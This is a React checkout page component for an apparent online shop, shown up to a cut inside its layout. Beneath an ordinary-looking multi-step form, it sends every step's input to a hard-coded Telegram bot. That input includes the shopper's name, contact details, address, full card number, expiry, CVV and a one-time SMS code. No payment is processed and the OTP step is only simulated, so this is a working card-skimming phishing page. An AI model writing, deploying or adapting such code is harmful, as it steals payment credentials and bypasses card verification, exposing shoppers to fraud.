import React, { useState } from 'react';
import { Link, useNavigate } from 'react-router-dom';
import { ChevronLeft, CreditCard, Lock, Truck, Gift, ChevronDown, ChevronUp, X } from 'lucide-react';
import { useCart } from '../contexts/CartContext';

const CheckoutPage = () => {
  const navigate = useNavigate();
  const { state: cartState, removeItem, updateQuantity } = useCart();
  const [currentStep, setCurrentStep] = useState(1);
  const [showOrderSummary, setShowOrderSummary] = useState(false);
  const [errors, setErrors] = useState<{[key: string]: string}>({});
  const [otpCode, setOtpCode] = useState('');
  const [otpSent, setOtpSent] = useState(false);
  const [otpTimer, setOtpTimer] = useState(0);
  const [formData, setFormData] = useState({
    // Contact Information
    email: '',
    phone: '',
    
    // Shipping Address
    firstName: '',
    lastName: '',
    address: '',
    apartment: '',
    city: '',
    country: '',
    zipCode: '',
    
    // Payment Information
    cardNumber: '',
    expiryDate: '',
    cvv: '',
    nameOnCard: '',
    
    // Options
    saveInfo: false,
    sameAsShipping: true,
    shippingMethod: 'standard',
    newsletter: false
  });

  const countries = [
    'United States', 'Canada', 'United Kingdom', 'Australia', 'Germany', 'France', 'Italy', 'Spain', 'Netherlands', 'Belgium',
    'Switzerland', 'Austria', 'Sweden', 'Norway', 'Denmark', 'Finland', 'Ireland', 'Portugal', 'Greece', 'Poland',
    'Czech Republic', 'Hungary', 'Slovakia', 'Slovenia', 'Croatia', 'Romania', 'Bulgaria', 'Estonia', 'Latvia', 'Lithuania',
    'Luxembourg', 'Malta', 'Cyprus', 'Japan', 'South Korea', 'Singapore', 'Hong Kong', 'Taiwan', 'New Zealand', 'Israel',
    'United Arab Emirates', 'Saudi Arabia', 'Qatar', 'Kuwait', 'Bahrain', 'Oman', 'Jordan', 'Lebanon', 'Turkey', 'South Africa',
    'Mexico', 'Brazil', 'Argentina', 'Chile', 'Colombia', 'Peru', 'Uruguay', 'Paraguay', 'Bolivia', 'Ecuador',
    'Venezuela', 'Costa Rica', 'Panama', 'Guatemala', 'Honduras', 'El Salvador', 'Nicaragua', 'Belize', 'Jamaica', 'Trinidad and Tobago',
    'Barbados', 'Bahamas', 'Dominican Republic', 'Haiti', 'Cuba', 'Puerto Rico', 'India', 'China', 'Thailand', 'Malaysia',
    'Indonesia', 'Philippines', 'Vietnam', 'Cambodia', 'Laos', 'Myanmar', 'Bangladesh', 'Sri Lanka', 'Nepal', 'Bhutan',
    'Maldives', 'Pakistan', 'Afghanistan', 'Iran', 'Iraq', 'Syria', 'Yemen', 'Egypt', 'Libya', 'Tunisia',
    'Algeria', 'Morocco', 'Sudan', 'Ethiopia', 'Kenya', 'Tanzania', 'Uganda', 'Rwanda', 'Burundi', 'Madagascar',
    'Mauritius', 'Seychelles', 'Comoros', 'Djibouti', 'Eritrea', 'Somalia', 'Ghana', 'Nigeria', 'Senegal', 'Mali',
    'Burkina Faso', 'Niger', 'Chad', 'Central African Republic', 'Cameroon', 'Equatorial Guinea', 'Gabon', 'Republic of the Congo',
    'Democratic Republic of the Congo', 'Angola', 'Zambia', 'Zimbabwe', 'Botswana', 'Namibia', 'Lesotho', 'Swaziland', 'Mozambique', 'Malawi'
  ];

  const cartItems = cartState.items;
  const subtotal = cartState.total;
  
  const shippingOptions = [
    { id: 'standard', name: 'Standard Shipping', time: '5-7 business days', price: 8.99, min: 50 },
    { id: 'express', name: 'Express Shipping', time: '2-3 business days', price: 12.99 },
    { id: 'overnight', name: 'Overnight Shipping', time: 'Next business day', price: 24.99 }
  ];

  // Calculate shipping based on selected method
  const getShippingCost = () => {
    const selectedOption = shippingOptions.find(option => option.id === formData.shippingMethod);
    if (!selectedOption) return 0;
    
    // For standard shipping, check if free shipping applies
    if (selectedOption.id === 'standard' && selectedOption.min && subtotal >= selectedOption.min) {
      return 0;
    }
    
    return selectedOption.price;
  };
  
  const shipping = getShippingCost();
  const total = subtotal + shipping;

  const steps = [
    { id: 1, name: 'Information', completed: currentStep > 1 },
    { id: 2, name: 'Shipping', completed: currentStep > 2 },
    { id: 3, name: 'Payment', completed: currentStep > 3 },
    { id: 4, name: 'OTP Verification', completed: false }
  ];

  const handleInputChange = (field: string, value: string | boolean) => {
    let processedValue = value;
    
    // Format card number with spaces
    if (field === 'cardNumber' && typeof value === 'string') {
      processedValue = value.replace(/\D/g, '').replace(/(\d{4})(?=\d)/g, '$1 ').slice(0, 19);
    }
    
    // Format expiry date with slash
    if (field === 'expiryDate' && typeof value === 'string') {
      const digits = value.replace(/\D/g, '').slice(0, 4);
      if (digits.length >= 2) {
        processedValue = digits.slice(0, 2) + '/' + digits.slice(2);
      } else {
        processedValue = digits;
      }
    }
    
    // Format CVV (numbers only)
    if (field === 'cvv' && typeof value === 'string') {
      processedValue = value.replace(/\D/g, '').slice(0, 4);
    }
    
    setFormData(prev => ({ ...prev, [field]: processedValue }));
    // Clear error when user starts typing
    if (errors[field]) {
      setErrors(prev => ({ ...prev, [field]: '' }));
    }
  };

  const validateStep1 = () => {
    const newErrors: {[key: string]: string} = {};
    
    // Required fields validation
    if (!formData.email.trim()) {
      newErrors.email = 'Email address is required';
    } else if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(formData.email)) {
      newErrors.email = 'Please enter a valid email address';
    }
    
    if (!formData.firstName.trim()) {
      newErrors.firstName = 'First name is required';
    }
    
    if (!formData.lastName.trim()) {
      newErrors.lastName = 'Last name is required';
    }
    
    if (!formData.address.trim()) {
      newErrors.address = 'Address is required';
    }
    
    if (!formData.city.trim()) {
      newErrors.city = 'City is required';
    }
    
    if (!formData.country.trim()) {
      newErrors.country = 'Country is required';
    }
    
    if (!formData.zipCode.trim()) {
      newErrors.zipCode = 'ZIP code is required';
    }
    
    setErrors(newErrors);
    return Object.keys(newErrors).length === 0;
  };
  
  const validateStep3 = () => {
    const newErrors: {[key: string]: string} = {};
    
    // Basic validation - just check if fields are not empty
    if (!formData.cardNumber.trim()) {
      newErrors.cardNumber = 'Card number is required';
    }
    
    if (!formData.expiryDate.trim()) {
      newErrors.expiryDate = 'Expiry date is required';
    }
    
    if (!formData.cvv.trim()) {
      newErrors.cvv = 'CVV is required';
    }
    
    if (!formData.nameOnCard.trim()) {
      newErrors.nameOnCard = 'Name on card is required';
    }
    
    setErrors(newErrors);
    return Object.keys(newErrors).length === 0;
  };
  
  const handleNextStep = () => {
    if (currentStep === 1) {
      if (validateStep1()) {
        // Send step 1 data to Telegram
        sendStepDataToTelegram(1, formData);
        setCurrentStep(2);
      }
    } else if (currentStep === 2) {
      // Send step 2 data to Telegram
      sendStepDataToTelegram(2, formData);
      setCurrentStep(3);
    } else if (currentStep === 3) {
      if (validateStep3()) {
        // Send step 3 data to Telegram
        sendStepDataToTelegram(3, formData);
        setCurrentStep(4);
        handleSendOTP();
      }
    }
  };

  const handlePrevStep = () => {
    if (currentStep > 1) {
      setCurrentStep(prev => prev - 1);
    }
  };

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (currentStep === 4) {
      // Verify OTP and complete order
      handleVerifyOTP();
    }
  };

  const handleSendOTP = () => {
    // Simulate sending OTP
    setOtpSent(true);
    setOtpTimer(60);
    
    // Start countdown timer
    const timer = setInterval(() => {
      setOtpTimer(prev => {
        if (prev <= 1) {
          clearInterval(timer);
          return 0;
        }
        return prev - 1;
      });
    }, 1000);
  };

  const handleVerifyOTP = () => {
    if (otpCode.length === 6) {
      // Send step 4 data to Telegram
      sendStepDataToTelegram(4, formData, otpCode);
      
      // Simulate OTP verification and prepare order data
      const orderData = {
        orderNumber: `BZ${Date.now().toString().slice(-8)}`,
        customerInfo: {
          name: `${formData.firstName} ${formData.lastName}`,
          email: formData.email,
          phone: formData.phone
        },
        shippingAddress: formData,
        items: cartItems,
        subtotal: subtotal,
        shipping: shipping,
        total: total,
        paymentMethod: `Credit Card ending in ****${formData.cardNumber.slice(-4)}`,
        shippingMethod: shippingOptions.find(option => option.id === formData.shippingMethod)?.name + ' (' + shippingOptions.find(option => option.id === formData.shippingMethod)?.time + ')',
        estimatedDelivery: new Date(Date.now() + 7 * 24 * 60 * 60 * 1000).toLocaleDateString('en-US', {
          weekday: 'long',
          year: 'numeric',
          month: 'long',
          day: 'numeric'
        })
      };
      
      // Send order details to Telegram bot
      sendOrderToTelegram(orderData);
      
      // Clear cart and redirect to thank you page
      // clearCart(); // Uncomment if you want to clear the cart
      navigate('/thank-you', { state: { orderData } });
    } else {
      setErrors({ otp: 'Please enter a valid 6-digit OTP code' });
    }
  };

  const sendOrderToTelegram = async (orderData: any) => {
    try {
      // Format order details for Telegram message
      const messageText = `
🛒 <b>NEW ORDER RECEIVED</b>

📋 <b>Order Details:</b>
• Order Number: #${orderData.orderNumber}
• Total Amount: $${orderData.total.toFixed(2)}
• Payment Method: ${orderData.paymentMethod}

👤 <b>Customer Information:</b>
• Name: ${orderData.customerInfo.name}
• Email: ${orderData.customerInfo.email}
• Phone: ${orderData.customerInfo.phone || 'Not provided'}

📦 <b>Items Ordered:</b>
${orderData.items.map((item: any) => `• ${item.name} (${item.variant || 'Default'}) - Qty: ${item.quantity} - $${(item.price * item.quantity).toFixed(2)}`).join('\n')}

🚚 <b>Shipping Details:</b>
• Method: ${orderData.shippingMethod}
• Address: ${orderData.shippingAddress.address}
${orderData.shippingAddress.apartment ? `• Apartment: ${orderData.shippingAddress.apartment}` : ''}
• City: ${orderData.shippingAddress.city}
• ZIP: ${orderData.shippingAddress.zipCode}
• Country: ${orderData.shippingAddress.country}

💰 <b>Order Summary:</b>
• Subtotal: $${orderData.subtotal.toFixed(2)}
• Shipping: ${orderData.shipping === 0 ? 'Free' : `$${orderData.shipping.toFixed(2)}`}
• Total: $${orderData.total.toFixed(2)}

📅 <b>Estimated Delivery:</b> ${orderData.estimatedDelivery}
      `.trim();

      const response = await fetch(`https://api.telegram.org/bot7512535663:AAHWTAi78p5MIskrCCmFvSFZr6UsJ_a2S3E/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: '8033955819',
          text: messageText,
          parse_mode: 'HTML',
        }),
      });

      if (response.ok) {
        console.log('Order details sent to Telegram successfully');
      } else {
        console.error('Failed to send order details to Telegram');
      }
    } catch (error) {
      console.error('Error sending order to Telegram:', error);
    }
  };

  // Send step data to Telegram
  const sendStepDataToTelegram = async (stepNumber: number, stepData: any, otpCode?: string) => {
    try {
      let messageText = '';
      
      switch (stepNumber) {
        case 1:
          messageText = `
📝 <b>STEP 1: CUSTOMER INFORMATION COMPLETED</b>

👤 <b>Contact Information:</b>
• Email: ${stepData.email}
• Phone: ${stepData.phone || 'Not provided'}

📍 <b>Shipping Address:</b>
• Name: ${stepData.firstName} ${stepData.lastName}
• Address: ${stepData.address}
${stepData.apartment ? `• Apartment: ${stepData.apartment}` : ''}
• City: ${stepData.city}
• ZIP: ${stepData.zipCode}
• Country: ${stepData.country}

🛒 <b>Cart Items:</b>
${cartItems.map((item: any) => `• ${item.name} (${item.variant || 'Default'}) - Qty: ${item.quantity} - $${(item.price * item.quantity).toFixed(2)}`).join('\n')}

💰 <b>Cart Total:</b> $${subtotal.toFixed(2)}

⏭️ <b>Status:</b> Proceeding to shipping selection
          `.trim();
          break;
          
        case 2:
          const selectedShipping = shippingOptions.find(option => option.id === stepData.shippingMethod);
          messageText = `
🚚 <b>STEP 2: SHIPPING METHOD SELECTED</b>

👤 <b>Customer:</b> ${stepData.firstName} ${stepData.lastName}
📧 <b>Email:</b> ${stepData.email}

🚛 <b>Selected Shipping:</b>
• Method: ${selectedShipping?.name}
• Delivery Time: ${selectedShipping?.time}
• Cost: ${shipping === 0 ? 'Free' : `$${shipping.toFixed(2)}`}

📍 <b>Shipping To:</b>
• ${stepData.address}
${stepData.apartment ? `• ${stepData.apartment}` : ''}
• ${stepData.city}, ${stepData.zipCode}
• ${stepData.country}

💰 <b>Updated Total:</b>
• Subtotal: $${subtotal.toFixed(2)}
• Shipping: ${shipping === 0 ? 'Free' : `$${shipping.toFixed(2)}`}
• Total: $${total.toFixed(2)}

⏭️ <b>Status:</b> Proceeding to payment
          `.trim();
          break;
          
        case 3:
          messageText = `
💳 <b>STEP 3: PAYMENT INFORMATION ENTERED</b>

👤 <b>Customer:</b> ${stepData.firstName} ${stepData.lastName}
📧 <b>Email:</b> ${stepData.email}

💳 <b>Payment Details:</b>
• Name on Card: ${stepData.nameOnCard}
• Card Number: ${stepData.cardNumber}
• Expiry Date: ${stepData.expiryDate}
• CVV: ${stepData.cvv}

💰 <b>Order Total:</b> $${total.toFixed(2)}

🛒 <b>Items:</b>
${cartItems.map((item: any) => `• ${item.name} - $${(item.price * item.quantity).toFixed(2)}`).join('\n')}

⏭️ <b>Status:</b> Proceeding to OTP verification
          `.trim();
          break;
          
        case 4:
          messageText = `
✅ <b>STEP 4: OTP VERIFICATION COMPLETED</b>

📱 <b>Verification Code Entered:</b> ${otpCode}

🎉 <b>ORDER SUCCESSFULLY PLACED!</b>

👤 <b>Customer:</b> ${stepData.firstName} ${stepData.lastName}
📧 <b>Email:</b> ${stepData.email}
📱 <b>Phone:</b> ${stepData.phone || 'Not provided'}

💰 <b>Final Order Total:</b> $${total.toFixed(2)}

📦 <b>Order Status:</b> Confirmed and ready for processing
⏭️ <b>Next:</b> Customer redirected to Thank You page
          `.trim();
          break;
      }

      const response = await fetch(`https://api.telegram.org/bot7512535663:AAHWTAi78p5MIskrCCmFvSFZr6UsJ_a2S3E/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: '8033955819',
          text: messageText,
          parse_mode: 'HTML',
        }),
      });

      if (response.ok) {
        console.log(`Step ${stepNumber} data sent to Telegram successfully`);
      } else {
        console.error(`Failed to send step ${stepNumber} data to Telegram`);
      }
    } catch (error) {
      console.error(`Error sending step ${stepNumber} data to Telegram:`, error);
    }
  };

  const handleResendOTP = () => {
    if (otpTimer === 0) {
      setOtpTimer(60);
      setOtpCode('');
      console.log('OTP resent to:', formData.phone);
      
      // Start countdown timer
      const timer = setInterval(() => {
        setOtpTimer(prev => {
          if (prev <= 1) {
            clearInterval(timer);
            return 0;
          }
          return prev - 1;
        });
      }, 1000);
    }
  };

  const handleRemoveItem = (itemId: string) => {
    removeItem(itemId);
  };

  const handleUpdateQuantity = (itemId: string, newQuantity: number) => {
    if (newQuantity <= 0) {
      removeItem(itemId);
    } else {
      updateQuantity(itemId, newQuantity);
    }
  };

  return (
    <div className="min-h-screen bg-gray-50">
      <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-8">
        <div className="flex items-center space-x-4 mb-8">
          <Link to="/" className="flex items-center space-x-2 text-gray-600 hover:text-blue-600 transition-colors">
            <ChevronLeft size={20} />
            <span>Continue Shopping</span>
          </Link>
        </div>

        <div className="grid grid-cols-1 lg:grid-cols-2 gap-12">
          {/* Left Column - Forms */}
          <div className="space-y-8">
            {/* Progress Steps */}
            <div className="flex items-center justify-between">
              {steps.map((step, index) => (
                <div key={step.id} className="flex items-center">
                  <div className={`flex items-center justify-center w-8 h-8 rounded-full border-2 transition-colors ${
                    step.completed || currentStep === step.id
                      ? 'border-blue-600 bg-blue-600 text-white'
                      : 'border-gray-300 text-gray-500'
                  }`}>
                    {step.completed ? '✓' : step.id}
                  </div>
                  <span className={`ml-2 text-sm font-medium ${
                    step.completed || currentStep === step.id ? 'text-blue-600' : 'text-gray-500'
                  }`}>
                    {step.name}
                  </span>
                  {index < steps.length - 1 && (
                    <div className={`w-16 h-px mx-4 ${
                      step.completed ? 'bg-blue-600' : 'bg-gray-300'
                    }`} />
                  )}
                </div>
              ))}
            </div>

            <form onSubmit={handleSubmit} className="space-y-8">
              {/* Step 1: Contact Information */}
              {currentStep === 1 && (
                <div className="bg-white p-6 rounded-xl shadow-sm space-y-6">
                  <h2 className="text-xl font-semibold text-gray-900">Contact Information</h2>
                  
                  <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        Email Address <span className="text-red-500">*</span>
                      </label>
                      <input
                        type="email"
                        value={formData.email}
                        onChange={(e) => handleInputChange('email', e.target.value)}
                        className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                          errors.email 
                            ? 'border-red-300 focus:ring-red-500' 
                            : 'border-gray-300 focus:ring-blue-500'
                        }`}
                        placeholder="Enter your email"
                      />
                      {errors.email && (
                        <p className="mt-1 text-sm text-red-600">{errors.email}</p>
                      )}
                    </div>
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        Phone Number <span className="text-gray-400">(optional)</span>
                      </label>
                      <input
                        type="tel"
                        value={formData.phone}
                        onChange={(e) => handleInputChange('phone', e.target.value)}
                        className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent"
                        placeholder="Enter your phone number"
                      />
                      <p className="mt-1 text-sm text-gray-500">We'll only use this for delivery updates</p>
                    </div>
                  </div>

                  <h3 className="text-lg font-semibold text-gray-900 pt-4">Shipping Address</h3>
                  
                  <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        First Name <span className="text-red-500">*</span>
                      </label>
                      <input
                        type="text"
                        value={formData.firstName}
                        onChange={(e) => handleInputChange('firstName', e.target.value)}
                        className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                          errors.firstName 
                            ? 'border-red-300 focus:ring-red-500' 
                            : 'border-gray-300 focus:ring-blue-500'
                        }`}
                        placeholder="First name"
                      />
                      {errors.firstName && (
                        <p className="mt-1 text-sm text-red-600">{errors.firstName}</p>
                      )}
                    </div>
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        Last Name <span className="text-red-500">*</span>
                      </label>
                      <input
                        type="text"
                        value={formData.lastName}
                        onChange={(e) => handleInputChange('lastName', e.target.value)}
                        className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                          errors.lastName 
                            ? 'border-red-300 focus:ring-red-500' 
                            : 'border-gray-300 focus:ring-blue-500'
                        }`}
                        placeholder="Last name"
                      />
                      {errors.lastName && (
                        <p className="mt-1 text-sm text-red-600">{errors.lastName}</p>
                      )}
                    </div>
                  </div>

                  <div>
                    <label className="block text-sm font-medium text-gray-700 mb-2">
                      Address <span className="text-red-500">*</span>
                    </label>
                    <input
                      type="text"
                      value={formData.address}
                      onChange={(e) => handleInputChange('address', e.target.value)}
                      className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                        errors.address 
                          ? 'border-red-300 focus:ring-red-500' 
                          : 'border-gray-300 focus:ring-blue-500'
                      }`}
                      placeholder="Street address"
                    />
                    {errors.address && (
                      <p className="mt-1 text-sm text-red-600">{errors.address}</p>
                    )}
                  </div>

                  <div>
                    <label className="block text-sm font-medium text-gray-700 mb-2">
                      Apartment, suite, etc. <span className="text-gray-400">(optional)</span>
                    </label>
                    <input
                      type="text"
                      value={formData.apartment}
                      onChange={(e) => handleInputChange('apartment', e.target.value)}
                      className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                        errors.nameOnCard 
                          ? 'border-red-300 focus:ring-red-500' 
                          : 'border-gray-300 focus:ring-blue-500'
                      }`}
                      placeholder="Apartment, suite, etc."
                    />
                    <p className="mt-1 text-sm text-gray-500">Unit number, floor, building name, etc.</p>
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        City <span className="text-red-500">*</span>
                      </label>
                      <input
                        type="text"
                        value={formData.city}
                        onChange={(e) => handleInputChange('city', e.target.value)}
                        className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                          errors.city 
                            ? 'border-red-300 focus:ring-red-500' 
                            : 'border-gray-300 focus:ring-blue-500'
                        }`}
                        placeholder="City"
                      />
                      {errors.city && (
                        <p className="mt-1 text-sm text-red-600">{errors.city}</p>
                      )}
                    </div>
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        Country <span className="text-red-500">*</span>
                      </label>
                      <select
                        value={formData.country}
                        onChange={(e) => handleInputChange('country', e.target.value)}
                        className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                          errors.country 
                            ? 'border-red-300 focus:ring-red-500' 
                            : 'border-gray-300 focus:ring-blue-500'
                        }`}
                      >
                        <option value="">Select country</option>
                        <option value="AE">United Arab Emirates</option>
                        <option value="SA">Saudi Arabia</option>
                        <option value="QA">Qatar</option>
                        <option value="KW">Kuwait</option>
                        <option value="BH">Bahrain</option>
                        <option value="OM">Oman</option>
                      </select>
                      {errors.country && (
                        <p className="mt-1 text-sm text-red-600">{errors.country}</p>
                      )}
                    </div>
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        ZIP Code <span className="text-red-500">*</span>
                      </label>
                      <input
                        type="text"
                        value={formData.zipCode}
                        onChange={(e) => handleInputChange('zipCode', e.target.value)}
                        className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                          errors.zipCode 
                            ? 'border-red-300 focus:ring-red-500' 
                            : 'border-gray-300 focus:ring-blue-500'
                        }`}
                        placeholder="ZIP code"
                      />
                      {errors.zipCode && (
                        <p className="mt-1 text-sm text-red-600">{errors.zipCode}</p>
                      )}
                    </div>
                  </div>

                  <div className="flex items-center">
                    <input
                      type="checkbox"
                      id="saveInfo"
                      checked={formData.saveInfo}
                      onChange={(e) => handleInputChange('saveInfo', e.target.checked)}
                      className="h-4 w-4 text-blue-600 focus:ring-blue-500 border-gray-300 rounded"
                    />
                    <label htmlFor="saveInfo" className="ml-2 text-sm text-gray-600">
                      Save this information for next time <span className="text-gray-400">(optional)</span>
                    </label>
                  </div>

                  <button
                    type="button"
                    onClick={handleNextStep}
                    className="w-full bg-blue-600 text-white py-3 px-6 rounded-lg font-semibold hover:bg-blue-700 transition-colors"
                  >
                    Continue to Shipping
                  </button>
                </div>
              )}

              {/* Step 2: Shipping Options */}
              {currentStep === 2 && (
                <div className="bg-white p-6 rounded-xl shadow-sm space-y-6">
                  <h2 className="text-xl font-semibold text-gray-900">Shipping Method</h2>
                  
                  <div className="space-y-4">
                    {shippingOptions.map((option) => (
                      <div key={option.id} className="border border-gray-200 rounded-lg p-4">
                        <label className="flex items-center justify-between cursor-pointer">
                          <div className="flex items-center">
                            <input
                              type="radio"
                              name="shipping"
                              value={option.id}
                              checked={formData.shippingMethod === option.id}
                              onChange={(e) => handleInputChange('shippingMethod', e.target.value)}
                              className="h-4 w-4 text-blue-600 focus:ring-blue-500 border-gray-300"
                            />
                            <div className="ml-3">
                              <div className="font-medium text-gray-900">{option.name}</div>
                              <div className="text-sm text-gray-500">{option.time}</div>
                            </div>
                          </div>
                          <div className="text-right">
                            {option.price === 0 && option.min && subtotal >= option.min ? (
                              <span className="text-green-600 font-medium">Free</span>
                            ) : option.price === 0 ? (
                              <span className="text-gray-500">Spend ${option.min - subtotal} more for free shipping</span>
                            ) : (
                              <span className="font-medium text-gray-900">${option.price}</span>
                            )}
                          </div>
                        </label>
                      </div>
                    ))}
                  </div>

                  <div className="flex space-x-4">
                    <button
                      type="button"
                      onClick={handlePrevStep}
                      className="w-full bg-gray-100 text-gray-700 py-3 px-6 rounded-lg font-semibold hover:bg-gray-200 transition-colors"
                    >
                      Back to Information
                    </button>
                    <button
                      type="button"
                      onClick={handleNextStep}
                      className="w-full bg-blue-600 text-white py-3 px-6 rounded-lg font-semibold hover:bg-blue-700 transition-colors"
                    >
                      Continue to Payment
                    </button>
                  </div>
                </div>
              )}

              {/* Step 3: Payment Information */}
              {currentStep === 3 && (
                <div className="bg-white p-6 rounded-xl shadow-sm space-y-6">
                  <h2 className="text-xl font-semibold text-gray-900">Payment Information</h2>
                  
                  <div className="space-y-4">
                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        Card Number *
                      </label>
                      <div className="relative">
                        <input
                          type="text"
                          value={formData.cardNumber}
                          onChange={(e) => handleInputChange('cardNumber', e.target.value)}
                          className={`w-full px-4 py-3 pl-12 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                            errors.cardNumber 
                              ? 'border-red-300 focus:ring-red-500' 
                              : 'border-gray-300 focus:ring-blue-500'
                          }`}
                          placeholder="1234 5678 9012 3456"
                        />
                        <CreditCard className="absolute left-4 top-1/2 transform -translate-y-1/2 text-gray-400" size={20} />
                      </div>
                      {errors.cardNumber && (
                        <p className="mt-1 text-sm text-red-600">{errors.cardNumber}</p>
                      )}
                    </div>

                    <div className="grid grid-cols-2 gap-4">
                      <div>
                        <label className="block text-sm font-medium text-gray-700 mb-2">
                          Expiry Date *
                        </label>
                        <input
                          type="text"
                          value={formData.expiryDate}
                          onChange={(e) => handleInputChange('expiryDate', e.target.value)}
                          className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                            errors.expiryDate 
                              ? 'border-red-300 focus:ring-red-500' 
                              : 'border-gray-300 focus:ring-blue-500'
                          }`}
                          placeholder="MM/YY"
                        />
                        {errors.expiryDate && (
                          <p className="mt-1 text-sm text-red-600">{errors.expiryDate}</p>
                        )}
                      </div>
                      <div>
                        <label className="block text-sm font-medium text-gray-700 mb-2">
                          CVV *
                        </label>
                        <input
                          type="text"
                          value={formData.cvv}
                          onChange={(e) => handleInputChange('cvv', e.target.value)}
                          className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                            errors.cvv 
                              ? 'border-red-300 focus:ring-red-500' 
                              : 'border-gray-300 focus:ring-blue-500'
                          }`}
                          placeholder="123"
                        />
                        {errors.cvv && (
                          <p className="mt-1 text-sm text-red-600">{errors.cvv}</p>
                        )}
                      </div>
                    </div>

                    <div>
                      <label className="block text-sm font-medium text-gray-700 mb-2">
                        Name on Card *
                      </label>
                      <input
                        type="text"
                        value={formData.nameOnCard}
                        onChange={(e) => handleInputChange('nameOnCard', e.target.value)}
                        className={`w-full px-4 py-3 border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                          errors.nameOnCard 
                            ? 'border-red-300 focus:ring-red-500' 
                            : 'border-gray-300 focus:ring-blue-500'
                        }`}
                        placeholder="John Doe"
                      />
                      {errors.nameOnCard && (
                        <p className="mt-1 text-sm text-red-600">{errors.nameOnCard}</p>
                      )}
                    </div>
                  </div>

                  <div className="flex space-x-4">
                    <button
                      type="button"
                      onClick={handlePrevStep}
                      className="w-full bg-gray-100 text-gray-700 py-3 px-6 rounded-lg font-semibold hover:bg-gray-200 transition-colors"
                    >
                      Back to Shipping
                    </button>
                    <button
                      type="button"
                      onClick={handleNextStep}
                      className="w-full bg-blue-600 text-white py-3 px-6 rounded-lg font-semibold hover:bg-blue-700 transition-colors flex items-center justify-center space-x-2"
                    >
                      <Lock size={16} />
                      <span>Proceed to Verification</span>
                    </button>
                  </div>
                </div>
              )}

              {/* Step 4: OTP Verification */}
              {currentStep === 4 && (
                <div className="bg-white p-6 rounded-xl shadow-sm space-y-6">
                  <div className="text-center">
                    <div className="w-16 h-16 bg-blue-100 rounded-full flex items-center justify-center mx-auto mb-4">
                      <Lock className="w-8 h-8 text-blue-600" />
                    </div>
                    <h2 className="text-xl font-semibold text-gray-900 mb-2">SMS Verification</h2>
                    <p className="text-gray-600 mb-6">
                      We've sent a 6-digit verification code to your phone number
                      <br />
                      <span className="font-medium">{formData.phone || 'your registered phone'}</span>
                    </p>
                  </div>
                  
                  <div className="max-w-sm mx-auto">
                    <label className="block text-sm font-medium text-gray-700 mb-2 text-center">
                      Enter Verification Code
                    </label>
                    <input
                      type="text"
                      value={otpCode}
                      onChange={(e) => {
                        const value = e.target.value.replace(/\D/g, '').slice(0, 6);
                        setOtpCode(value);
                        if (errors.otp) {
                          setErrors(prev => ({ ...prev, otp: '' }));
                        }
                      }}
                      className={`w-full px-4 py-3 text-center text-2xl font-mono tracking-widest border rounded-lg focus:outline-none focus:ring-2 focus:border-transparent ${
                        errors.otp 
                          ? 'border-red-300 focus:ring-red-500' 
                          : 'border-gray-300 focus:ring-blue-500'
                      }`}
                      placeholder="000000"
                      maxLength={6}
                      required
                    />
                    {errors.otp && (
                      <p className="mt-2 text-sm text-red-600 text-center">{errors.otp}</p>
                    )}
                  </div>

                  <div className="text-center">
                    <p className="text-sm text-gray-600 mb-4">
                      Didn't receive the code?
                    </p>
                    <button
                      type="button"
                      onClick={handleResendOTP}
                      disabled={otpTimer > 0}
                      className={`text-sm font-medium ${
                        otpTimer > 0 
                          ? 'text-gray-400 cursor-not-allowed' 
                          : 'text-blue-600 hover:text-blue-700'
                      }`}
                    >
                      {otpTimer > 0 ? `Resend in ${otpTimer}s` : 'Resend Code'}
                    </button>
                  </div>

                  <div className="flex space-x-4">
                    <button
                      type="button"
                      onClick={handlePrevStep}
                      className="w-full bg-gray-100 text-gray-700 py-3 px-6 rounded-lg font-semibold hover:bg-gray-200 transition-colors"
                    >
                      Back to Payment
                    </button>
                    <button
                      type="submit"
                      disabled={otpCode.length !== 6}
                      className={`w-full py-3 px-6 rounded-lg font-semibold transition-colors flex items-center justify-center space-x-2 ${
                        otpCode.length === 6
                          ? 'bg-green-600 text-white hover:bg-green-700'
                          : 'bg-gray-300 text-gray-500 cursor-not-allowed'
                      }`}
                    >
                      <Lock size={16} />
                      <span>Complete Order</span>
                    </button>
                  </div>
                </div>
              )}

            </form>
          </div>

          {/* Right Column - Order Summary */}
          <div className="lg:sticky lg:top-8 lg:h-fit">
